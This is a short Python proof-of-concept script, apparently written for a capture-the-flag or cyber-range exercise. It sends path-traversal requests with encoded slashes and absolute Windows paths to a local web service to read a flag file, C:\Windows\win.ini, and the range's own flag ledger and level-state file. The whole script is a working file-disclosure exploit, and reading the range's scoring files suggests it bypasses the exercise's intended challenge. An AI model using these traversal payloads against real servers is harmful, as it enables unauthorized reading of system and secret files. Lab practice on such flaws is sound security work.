# -*- coding: utf-8 -*-
import requests, json
BASE = "http://127.0.0.1:8890"

def show(path, maxlen=600):
    r = requests.get(BASE + path, timeout=8)
    print("=" * 100)
    print("GET %s%s" % (BASE, path))
    print("-> %d" % r.status_code)
    t = r.text
    print(t[:maxlen] + (" ...[truncated]" if len(t) > maxlen else ""))
    return r

# A. core proof: relative traversal (encoded slash) hits secret/flag.txt AND issues L4 flag
show("/media/..%2fsecret%2fflag.txt")
# B. absolute path -> OS-wide file read (C:\Windows\win.ini)
show("/media/C:%5CWindows%5Cwin.ini")
# C. read the flag ledger of the range itself (all L4 flags)
r = show("/media/..%2f..%2f..%2f..%2fdata%2frange_flags.log", 2600)
# D. read the level state file
show("/media/..%2f..%2f..%2f..%2fdata%2frange_level.txt")
